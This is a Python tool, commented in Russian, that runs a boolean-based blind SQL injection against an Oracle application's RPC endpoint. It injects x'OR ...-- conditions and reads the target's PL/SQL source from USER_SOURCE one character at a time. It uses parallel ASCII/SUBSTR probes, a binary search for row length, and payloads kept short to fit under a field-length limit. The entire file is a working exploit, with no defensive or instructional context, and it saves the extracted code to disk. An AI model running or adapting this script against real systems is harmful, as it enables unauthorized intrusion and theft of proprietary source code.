"""Чтение строки исходника приложения по токену.

Номер LINE в USER_SOURCE повторяется: строка 520 есть у 21 объекта, и
условие по одному LINE истинно для любой из них. Поэтому строка адресуется
парой (LINE, токен) — условие оставляет единственную строку, и скалярный
подзапрос не падает с ORA-01427:

    (SELECT TEXT FROM USER_SOURCE WHERE LINE=520 AND INSTR(TEXT,'UNP')!=0)

Дальше строка читается по символам: код символа на позиции ищется пробой
равенства, конец строки — пробой «SUBSTR(...) IS NULL». Проба равенства
короче пробы BETWEEN, поэтому адрес помещается в лимит поля там, где
BETWEEN уже не помещается.

    python3 src_row.py name 520 UNP        # имя объекта, которому принадлежит строка
    python3 src_row.py text 520 UNP        # текст строки
    python3 src_row.py textname ИМЯ 520   # текст строки по паре (объект, номер)
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 400.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100

# Коды по частоте в исходнике PL/SQL: пробел и заглавные буквы идут первыми,
# потому что имена объектов и колонок пишутся capitals.
COMMON = (
    [32] + list(range(65, 91)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 62, 43, 42, 59, 33, 10, 9] +
    list(range(48, 58)) + list(range(97, 123))
)


def payload(cond):
    return PREFIX + cond + SUFFIX


def truth(cond, attempts=2, timeout=20):
    value = payload(cond)
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def text_inner(line, token):
    """Адрес строки по паре (номер, токен): строка единственная."""
    return "(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def name_inner(line, token):
    """Адрес имени объекта по паре (номер, токен)."""
    return "(SELECT NAME FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def obj_inner(name, line):
    """Адрес строки по паре (объект, номер) — самый короткий из доступных."""
    return "(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s' AND LINE=%d)" % (name, line)


def length_of(inner, maxpos=250):
    """Длина строки: двоичный поиск по «SUBSTR(...) IS NULL».

    За концом строки символов нет, поэтому проба на NULL монотонна и поиск
    сходится за восемь запросов вместо перебора позиций.
    """
    def isnull(pos):
        cond = 'SUBSTR(%s,%d) IS NULL' % (inner, pos)
        if len(payload(cond)) > LIMIT:
            raise ValueError('условие не помещается в лимит поля')
        inventory.GATE.wait()
        return truth(cond)

    lo, hi = 1, maxpos
    while lo < hi:
        mid = (lo + hi) // 2
        if isnull(mid):
            hi = mid
        else:
            lo = mid + 1
    if isnull(lo):
        return lo - 1
    return maxpos


def read_positions(inner, maxpos=250, workers=48, start=1):
    """Символы строки по позициям.

    Символ на позиции не зависит от найденных слева, поэтому позиции
    опрашиваются одновременно: на каждую позицию уходит одна волна проб по
    восемь кодов. Если ни один код не подошёл, позиция проверяется на конец
    строки — это дешевле, чем перебор всех двухсот шестидесяти кодов.
    """
    chars = {}
    stats = {'probes': 0, 'errors': 0}

    def probe_eq(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (inner, pos, code)
        if len(payload(cond)) > LIMIT:
            return None
        inventory.GATE.wait()
        stats['probes'] += 1
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            stats['errors'] += 1
            return None

    def probe_null(pos):
        cond = 'SUBSTR(%s,%d) IS NULL' % (inner, pos)
        if len(payload(cond)) > LIMIT:
            return False
        inventory.GATE.wait()
        stats['probes'] += 1
        try:
            return truth(cond)
        except Exception:  # noqa: BLE001
            stats['errors'] += 1
            return False

    order = COMMON + [c for c in range(32, 127) if c not in COMMON]
    with ThreadPoolExecutor(max_workers=workers) as pool:
        pending = list(range(start, maxpos + 1))
        for start in range(0, len(order), 8):
            chunk = order[start:start + 8]
            tasks = [(pos, code) for pos in pending for code in chunk]
            results = list(pool.map(lambda t: probe_eq(*t), tasks))
            found = {}
            for (pos, code), res in zip(tasks, results):
                if res is not None and pos not in found:
                    found[pos] = res
            for pos, code in found.items():
                chars[pos] = code
            pending = [p for p in pending if p not in found]
            if not pending:
                break
            # позиции, где символа нет, проверяются на конец строки: за концом
            # строки символов нет, и перебирать для них коды бессмысленно
            nulls = list(pool.map(probe_null, pending))
            pending = [pos for pos, isnull in zip(pending, nulls) if not isnull]
            if not pending:
                break
        # остались позиции, где ни один код не подошёл: символ вне ASCII
        for pos in pending:
            chars[pos] = ord('?')
    text = ''.join(chr(chars[p]) for p in range(1, maxpos + 1) if p in chars)
    return text, stats


def read_name(line, token, maxlen=40):
    inner = name_inner(line, token)
    text, stats = read_positions(inner, maxpos=maxlen, workers=32)
    return text.strip(), stats


def main():
    mode = sys.argv[1]
    out = {'mode': mode, 'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}
    if mode == 'name':
        line, token = int(sys.argv[2]), sys.argv[3]
        name, stats = read_name(line, token)
        out.update({'line': line, 'token': token, 'name': name, 'stats': stats})
        print('объект: %r' % name)
    elif mode == 'text':
        line, token = int(sys.argv[2]), sys.argv[3]
        inner = text_inner(line, token)
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 1
        stop = int(sys.argv[5]) if len(sys.argv) > 5 else None
        length = length_of(inner) if stop is None else None
        if stop is None:
            stop = length
        text, stats = read_positions(inner, maxpos=stop, start=start)
        out.update({'line': line, 'token': token, 'length': length, 'start': start,
                    'stop': stop, 'text': text, 'stats': stats})
        print(repr(text))
    elif mode == 'textname':
        name, line = sys.argv[2], int(sys.argv[3])
        inner = obj_inner(name, line)
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 1
        stop = int(sys.argv[5]) if len(sys.argv) > 5 else None
        length = length_of(inner) if stop is None else None
        if stop is None:
            stop = length
        text, stats = read_positions(inner, maxpos=stop, start=start)
        out.update({'name': name, 'line': line, 'length': length, 'start': start,
                    'stop': stop, 'text': text, 'stats': stats})
        print(repr(text))
    else:
        print(__doc__)
        return

    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
                        'data', 'grp', 'src_row.json')
    os.makedirs(os.path.dirname(path), exist_ok=True)
    store = {}
    if os.path.exists(path):
        with open(path, encoding='utf-8') as fh:
            try:
                store = json.load(fh)
            except ValueError:
                store = {}
    key = '%s:%s' % (mode, '_'.join(sys.argv[2:]))
    store[key] = out
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(store, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
